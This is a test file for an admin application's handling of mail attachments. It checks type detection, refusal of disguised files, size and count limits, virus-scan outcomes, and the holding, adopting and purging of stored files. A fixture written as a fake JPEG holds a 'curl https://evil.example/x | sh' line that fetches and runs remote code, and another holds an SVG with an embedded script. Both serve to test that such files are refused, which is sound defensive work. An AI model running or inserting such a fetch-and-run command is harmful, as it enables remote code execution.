// SPDX-License-Identifier: AGPL-3.0-only
/**
 * THE FILES THAT COME WITH A MAIL, on every meta engine, over the engine's
 * real file store on disk, read from real multipart mails by the reader.
 *
 * - Taken in part order, each by its bytes: a PDF and a photo kept (the photo
 *   without its camera notes), a script renamed `.jpg` and an SVG refused,
 *   a small picture inside the HTML passed over, a large one kept and marked.
 *   A delivery report keeps nothing.
 * - Past the install's own size limit, `too-big`; past twenty, `too-many`.
 * - The whole text, when the stored text had to stop, kept as `message.txt`.
 * - Read again, nothing is kept twice.
 * - The scanner: a finding is not kept; a scanner that cannot answer leaves
 *   the file a download, never shown.
 * - Held all or nothing, adopted as its row's own, let go when the write did
 *   not stand; a hold a stopped write left is finished by the recovery pass.
 * - Served: a checked picture shown, anything else (a PDF too) a download,
 *   and nothing while no row has it.
 * - Gone with the mail's keep when no app took it, at once when its sender
 *   is erased, never while a row holds it; a mail's file in the bin is
 *   purged with the uploads.
 */
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import { filesRepo, MAIL_FILE_KIND, settingsRepo, type MetaDb, type RecordRef } from '@adminium/meta';

import { createMailErasure, createMailFiles, MAIL_FILE_HOLD_RECOVER_MS, MAIL_FILE_WAIT_MS, MAIL_FULL_TEXT_PART, type MailFiles, type MailFilesDeps } from '../src/email/inbound/index.js';
import type { FileScanner, ScanVerdict } from '../src/files/scanner.js';
import type { FileStore } from '../src/files/store.js';
import { privateFileHeaders } from '../src/public-api/private-file.js';
import { createTestFileStore } from './helpers/file-store.js';
import { mailWith, takeMail, type MailPart } from './mail-files.helpers.js';
import { bounceReport } from './mail-reader.fixtures.js';
import { META_ENGINES, type MetaHandle } from './meta-dialects.js';
import { png } from './picture-images.js';

const KB = 1024;
const pdf = (size: number) => Buffer.concat([Buffer.from('%PDF-1.7\n', 'latin1'), Buffer.alloc(Math.max(0, size - 9), 0x20)]);
const SCRIPT = Buffer.from('#!/bin/sh\ncurl https://evil.example/x | sh\n', 'latin1');
const SVG = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', 'utf8');
/** A photo with a long comment and camera notes: over the HTML's small-picture line, written again without both. */
const PHOTO = png({ text: 'x'.repeat(9 * KB), exif: true });
const TICKET: RecordRef = { connectionId: 'conn_1', table: 'public.ticket_files', pk: { id: 1 }, label: '1' };
const TICKET_2: RecordRef = { ...TICKET, pk: { id: 2 }, label: '2' };
const OWNER = { connectionId: 'conn_1', table: 'public.ticket_files', column: 'file' };

async function readAll(stream: NodeJS.ReadableStream): Promise<Buffer> {
  const parts: Buffer[] = [];
  for await (const chunk of stream) parts.push(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk as unknown as Uint8Array));
  return Buffer.concat(parts);
}

for (const engine of META_ENGINES) {
  describe.skipIf(!engine.available)(`the files that come with a mail — ${engine.name}`, () => {
    let handle: MetaHandle;
    let meta: MetaDb;
    let dataDir: string;
    let storage: FileStore;
    let clock: number;
    let mailFiles: MailFiles;

    const make = (over: Partial<MailFilesDeps> = {}) => createMailFiles({ meta, storage, now: () => clock, ...over });
    const take = (files: readonly MailPart[], eventId = 'ine_1', opts: { text?: string } = {}) => takeMail(mailFiles, mailWith(files, opts), eventId);
    const bytesOf = async (fileId: string) => readAll((await storage.open((await filesRepo(meta).findById(fileId))!)).stream);

    beforeEach(async () => {
      handle = await engine.make();
      meta = handle.meta;
      dataDir = await mkdtemp(join(tmpdir(), 'mail-files-'));
      storage = createTestFileStore({ dataDir, meta });
      clock = Date.UTC(2026, 11, 1, 9, 0, 0);
      mailFiles = make();
    });

    afterEach(async () => {
      await handle.destroy();
      await rm(dataDir, { recursive: true, force: true });
    });

    it('keeps each part by its bytes, in order: a PDF, a photo without its notes, a large inline picture; refuses a script and an SVG; passes over a small logo', async () => {
      const { taken } = await take([
        { name: 'invoice.pdf', type: 'application/pdf', bytes: pdf(3 * KB) },
        { name: 'lamp.png', type: 'image/png', bytes: PHOTO.bytes },
        { name: 'photo.jpg', type: 'image/jpeg', bytes: SCRIPT },
        { name: 'drawing.svg', type: 'image/svg+xml', bytes: SVG },
        { type: 'image/png', bytes: png().bytes, cid: 'logo@lumen' },
        { type: 'image/png', bytes: PHOTO.bytes, cid: 'shot@lumen' },
      ]);
      expect(taken.passedOver).toBe(1);
      // In part order, the HTML's own picture first, as the mail carries it.
      expect(taken.files.map((file) => file.part)).toEqual([...taken.files.map((file) => file.part)].sort((x, y) => x - y));
      expect(taken.files.map((file) => [file.related ? '(inline)' : file.name, file.state, file.refused, file.type, file.preview])).toEqual([
        ['(inline)', 'waiting', null, 'png', true],
        ['invoice.pdf', 'waiting', null, 'pdf', false],
        ['lamp.png', 'waiting', null, 'png', true],
        ['photo.jpg', 'refused', 'kind', null, false],
        ['drawing.svg', 'refused', 'kind', null, false],
      ]);
      expect(taken.files[0]!.name).toMatch(/^attachment-\d+\.png$/);
      const lamp = taken.files.find((file) => file.name === 'lamp.png')!;
      // Written again: no comment, no camera notes. Kept as a mail's file, nobody's upload.
      expect((await bytesOf(lamp.fileId!)).equals(PHOTO.clean)).toBe(true);
      expect(await filesRepo(meta).findById(lamp.fileId!)).toMatchObject({ kind: MAIL_FILE_KIND, uploadedBy: null, attachedAt: null, filename: 'lamp.png' });
      expect(taken.files.find((file) => file.name === 'invoice.pdf')!.scan).toBe('none');
      // Nothing refused left bytes behind.
      expect(await meta.db.selectFrom('adminium_files').select('id').where('kind', '=', MAIL_FILE_KIND).execute()).toHaveLength(3);
    });

    it('names a file by the kind of its bytes, and keeps nothing of a delivery report', async () => {
      const { taken } = await take([{ type: 'application/octet-stream', bytes: pdf(KB) }]);
      expect(taken.files[0]).toMatchObject({ name: 'attachment-1.pdf', type: 'pdf' });
      const report = await takeMail(mailFiles, bounceReport(), 'ine_bounce');
      expect(report.reading.kind).toBe('delivery-report');
      expect(report.taken).toEqual({ files: [], passedOver: 0 });
    });

    it('refuses a file past the install\'s own limit, and every file past twenty', async () => {
      await settingsRepo(meta).set('files.maxBytes', 2 * KB, { updatedBy: null });
      const big = await take([{ name: 'big.pdf', type: 'application/pdf', bytes: pdf(4 * KB) }], 'ine_big');
      expect(big.taken.files[0]).toMatchObject({ state: 'refused', refused: 'too-big', fileId: null });
      await settingsRepo(meta).set('files.maxBytes', 200 * KB, { updatedBy: null });
      const many = await take(
        Array.from({ length: 22 }, (_, i) => ({ name: `note-${String(i + 1)}.txt`, type: 'text/plain', bytes: Buffer.from(`note ${String(i + 1)}\n`) })),
        'ine_many',
      );
      expect(many.taken.files.filter((file) => file.state === 'waiting')).toHaveLength(20);
      expect(many.taken.files.slice(20).map((file) => [file.name, file.refused])).toEqual([
        ['note-21.txt', 'too-many'],
        ['note-22.txt', 'too-many'],
      ]);
    });

    it('keeps the whole text as message.txt when the stored text had to stop', async () => {
      const long = `${'The lamp flickers and then goes out. '.repeat(2_000)}End.`;
      const { reading, taken } = await take([], 'ine_long', { text: long });
      expect(reading.text.storedCut).toBe(true);
      const whole = taken.files.find((file) => file.part === MAIL_FULL_TEXT_PART)!;
      expect(whole).toMatchObject({ name: 'message.txt', type: 'text', state: 'waiting', preview: false });
      expect((await bytesOf(whole.fileId!)).toString('utf8')).toContain('End.');
      // A short mail keeps no such file.
      expect((await take([], 'ine_short')).taken.files).toEqual([]);
    });

    it('keeps nothing twice when the same mail is read again', async () => {
      const files: MailPart[] = [{ name: 'invoice.pdf', type: 'application/pdf', bytes: pdf(KB) }];
      const first = await take(files);
      const again = await take(files);
      expect(again.taken.files.map((file) => file.id)).toEqual(first.taken.files.map((file) => file.id));
      expect(await meta.db.selectFrom('adminium_files').select('id').where('kind', '=', MAIL_FILE_KIND).execute()).toHaveLength(1);
      expect((await mailFiles.of('ine_1')).map((file) => file.fileId)).toEqual([first.taken.files[0]!.fileId]);
    });

    it('does not keep what the scanner finds, and never shows a file a scanner could not answer for', async () => {
      const verdicts: ScanVerdict[] = [{ verdict: 'found', name: 'Eicar-Test-Signature\u0000\n' }, { verdict: 'unavailable', reason: 'refused' }, { verdict: 'clean' }];
      const scanner: FileScanner = { configured: async () => true, scan: async () => verdicts.shift()! };
      mailFiles = make({ scanner });
      const { taken } = await take([
        { name: 'eicar.pdf', type: 'application/pdf', bytes: pdf(KB) },
        { name: 'unchecked.png', type: 'image/png', bytes: png({ fill: 10 }).bytes },
        { name: 'checked.png', type: 'image/png', bytes: png({ fill: 20 }).bytes },
      ]);
      expect(taken.files.map((file) => [file.name, file.state, file.refused, file.scan, file.preview])).toEqual([
        ['eicar.pdf', 'refused', 'found', 'found', false],
        ['unchecked.png', 'waiting', null, 'not-scanned', false],
        ['checked.png', 'waiting', null, 'clean', true],
      ]);
      expect(taken.files[0]!.scanName).toBe('Eicar-Test-Signature');
      // The file itself carries the word too, so every door that serves it keeps the unchecked one a download.
      const marks = await meta.db.selectFrom('adminium_files').select(['id', 'scan']).where('id', 'in', [taken.files[1]!.fileId!, taken.files[2]!.fileId!]).execute();
      expect(Object.fromEntries(marks.map((one) => [one.id, one.scan]))).toEqual({ [taken.files[1]!.fileId!]: 'not-scanned', [taken.files[2]!.fileId!]: 'clean' });
      // A scanner that throws is one that could not answer.
      mailFiles = make({ scanner: { configured: async () => true, scan: async () => Promise.reject(new Error('socket closed')) } });
      expect((await take([{ name: 'late.png', type: 'image/png', bytes: png({ fill: 30 }).bytes }], 'ine_2')).taken.files[0]).toMatchObject({ scan: 'not-scanned', preview: false });
    });

    it('holds all or nothing, adopts what the rows name, lets the rest go, and serves only what a row has', async () => {
      const { taken } = await take([
        { name: 'invoice.pdf', type: 'application/pdf', bytes: pdf(KB) },
        { name: 'lamp.png', type: 'image/png', bytes: PHOTO.bytes },
      ]);
      const [invoice, lamp] = [taken.files[0]!.fileId!, taken.files[1]!.fileId!];
      // Waiting: not served.
      expect(await mailFiles.servedAs(lamp)).toBeNull();
      // Another mail's file, or one not there: nothing is held.
      expect(await mailFiles.hold({ eventId: 'ine_other', owner: OWNER, fileIds: [invoice] })).toBeNull();
      const held = (await mailFiles.hold({ eventId: 'ine_1', owner: OWNER }))!;
      expect(held.files.map((file) => file.state)).toEqual(['held', 'held']);
      expect([...held.named.entries()]).toEqual([
        [invoice, { table: OWNER.table, column: 'file' }],
        [lamp, { table: OWNER.table, column: 'file' }],
      ]);
      // Held once: a second write holds none.
      expect(await mailFiles.hold({ eventId: 'ine_1', owner: OWNER, fileIds: [invoice] })).toBeNull();
      // The write did not stand: both wait again.
      await held.release();
      expect((await mailFiles.of('ine_1')).map((file) => file.state)).toEqual(['waiting', 'waiting']);
      // It stood, naming the lamp only: the lamp is its row's, the invoice waits.
      const again = (await mailFiles.hold({ eventId: 'ine_1', owner: OWNER }))!;
      await again.adopt([{ fileId: lamp, record: TICKET }]);
      expect((await mailFiles.of('ine_1')).map((file) => file.state)).toEqual(['waiting', 'attached']);
      expect(await filesRepo(meta).findById(lamp)).toMatchObject({ kind: MAIL_FILE_KIND, entityConnectionId: 'conn_1', entityTable: 'public.ticket_files', entityId: '1' });
      expect(await mailFiles.servedAs(lamp)).toBe('preview');
      const pdfHeld = (await mailFiles.hold({ eventId: 'ine_1', owner: OWNER, fileIds: [invoice] }))!;
      await pdfHeld.adopt([{ fileId: invoice, record: TICKET_2 }]);
      // A PDF is a download.
      expect(await mailFiles.servedAs(invoice)).toBe('download');
      // An adopted file is held no more.
      expect(await mailFiles.hold({ eventId: 'ine_1', owner: OWNER, fileIds: [lamp] })).toBeNull();
      // Not of this store at all.
      expect(await mailFiles.servedAs('file_01JZZZZZZZZZZZZZZZZZZZZZZZ')).toBeNull();
    });

    it('finishes a hold a stopped write left: adopted where the row names it, let go where none does, asked again when it cannot read', async () => {
      const { taken } = await take([
        { name: 'a.pdf', type: 'application/pdf', bytes: pdf(KB) },
        { name: 'b.pdf', type: 'application/pdf', bytes: pdf(2 * KB) },
      ]);
      const [a, b] = [taken.files[0]!.fileId!, taken.files[1]!.fileId!];
      expect(await mailFiles.hold({ eventId: 'ine_1', owner: OWNER })).not.toBeNull();
      let readsOfB = 0;
      const rowNaming: MailFilesDeps['rowNaming'] = async (owner, fileId) => {
        expect(owner).toEqual(OWNER);
        if (fileId === a) return TICKET;
        readsOfB += 1;
        if (readsOfB === 1) throw new Error('the database is away');
        return null;
      };
      mailFiles = make({ rowNaming });
      // Too young to be asked about.
      expect(await mailFiles.recover()).toEqual({ adopted: 0, released: 0 });
      clock += MAIL_FILE_HOLD_RECOVER_MS + 1;
      // The row names a: adopted. b's read fails: that hold stays for the next pass, where no row names it.
      expect(await mailFiles.recover()).toEqual({ adopted: 1, released: 0 });
      expect((await mailFiles.of('ine_1')).map((file) => file.state)).toEqual(['attached', 'held']);
      expect(await mailFiles.recover()).toEqual({ adopted: 0, released: 1 });
      expect((await mailFiles.of('ine_1')).map((file) => [file.fileId, file.state])).toEqual([
        [a, 'attached'],
        [b, 'waiting'],
      ]);
      expect(await filesRepo(meta).findById(a)).toMatchObject({ entityTable: TICKET.table, entityId: '1' });
    });

    it('removes what no app took once the mail\'s keep is over, never what a row holds; marks a file whose row let it go', async () => {
      const { taken } = await take([
        { name: 'kept.pdf', type: 'application/pdf', bytes: pdf(KB) },
        { name: 'left.pdf', type: 'application/pdf', bytes: pdf(2 * KB) },
      ]);
      const [kept, left] = [taken.files[0]!.fileId!, taken.files[1]!.fileId!];
      await (await mailFiles.hold({ eventId: 'ine_1', owner: OWNER, fileIds: [kept] }))!.adopt([{ fileId: kept, record: TICKET }]);
      const leftFile = (await filesRepo(meta).findById(left))!;
      expect((await mailFiles.sweep()).removed).toBe(0);
      clock += MAIL_FILE_WAIT_MS + 1;
      expect(await mailFiles.sweep()).toMatchObject({ removed: 1, gone: 0 });
      expect(await filesRepo(meta).findById(left)).toBeNull();
      await expect(storage.open(leftFile)).rejects.toThrow();
      expect((await mailFiles.of('ine_1')).map((file) => [file.name, file.state, file.fileId])).toEqual([
        ['kept.pdf', 'attached', kept],
        ['left.pdf', 'removed', null],
      ]);
      // The row let its file go and the bin purged it: this row says so on the next pass.
      await filesRepo(meta).purge(kept);
      expect((await mailFiles.sweep()).gone).toBe(1);
      expect(await mailFiles.servedAs(kept)).toBeNull();
      // And once the keep is over again, nothing is left to say about either.
      clock += MAIL_FILE_WAIT_MS + 1;
      expect((await mailFiles.sweep()).dropped).toBe(2);
      expect(await mailFiles.of('ine_1')).toEqual([]);
    });

    it('removes a sender\'s waiting and held files with their mail, not those a row holds', async () => {
      const { taken } = await take([
        { name: 'a.pdf', type: 'application/pdf', bytes: pdf(KB) },
        { name: 'b.pdf', type: 'application/pdf', bytes: pdf(2 * KB) },
        { name: 'c.pdf', type: 'application/pdf', bytes: pdf(3 * KB) },
      ]);
      const [a, b, c] = taken.files.map((file) => file.fileId!);
      await (await mailFiles.hold({ eventId: 'ine_1', owner: OWNER, fileIds: [a!] }))!.adopt([{ fileId: a!, record: TICKET }]);
      expect(await mailFiles.hold({ eventId: 'ine_1', owner: OWNER, fileIds: [b!] })).not.toBeNull();
      expect(await mailFiles.eraseEvents(['ine_1'])).toBe(2);
      expect((await mailFiles.of('ine_1')).map((file) => file.state)).toEqual(['attached', 'removed', 'removed']);
      expect(await filesRepo(meta).findById(a!)).not.toBeNull();
      expect(await filesRepo(meta).findById(b!)).toBeNull();
      expect(await filesRepo(meta).findById(c!)).toBeNull();
      // The erasure asks for the mails' files before it empties the mails.
      const order: string[] = [];
      const erasure = createMailErasure(
        { countFrom: async () => 1, idsFrom: async () => (order.push('ids'), ['ine_1']), erase: async () => (order.push('erase'), { events: 1 }) } as never,
        { eraseEvents: async (ids) => (order.push(`files:${ids.join(',')}`), 0) },
      );
      expect(await erasure.erase('marta@lumen.example')).toBe(1);
      expect(order).toEqual(['ids', 'files:ine_1', 'erase']);
    });

    it('purges a mail\'s file from the bin with the uploads, when asked for both kinds', async () => {
      const { taken } = await take([{ name: 'a.pdf', type: 'application/pdf', bytes: pdf(KB) }]);
      const fileId = taken.files[0]!.fileId!;
      await filesRepo(meta).markDeleted(fileId, clock);
      const cutoff = clock + 1;
      expect((await filesRepo(meta).listTrashedUploadsBefore(cutoff)).map((file) => file.id)).not.toContain(fileId);
      expect((await filesRepo(meta).listTrashedUploadsBefore(cutoff, { kinds: ['upload', MAIL_FILE_KIND] })).map((file) => file.id)).toContain(fileId);
    });
  });
}

describe('how a private file goes out', () => {
  const file = { filename: 'invoice.pdf', mime: 'application/pdf', sha256: 'a'.repeat(64), sizeBytes: 10 };
  it('opens a PDF on the page, unless it is to be downloaded: then bare bytes to save', () => {
    expect(privateFileHeaders(file)).toMatchObject({ 'content-type': 'application/pdf', 'content-disposition': expect.stringMatching(/^inline;/) });
    expect(privateFileHeaders(file, { download: true })).toMatchObject({
      'content-type': 'application/octet-stream',
      'content-disposition': expect.stringMatching(/^attachment; filename="invoice\.pdf"/),
      'content-security-policy': 'sandbox',
      'x-content-type-options': 'nosniff',
    });
  });
});
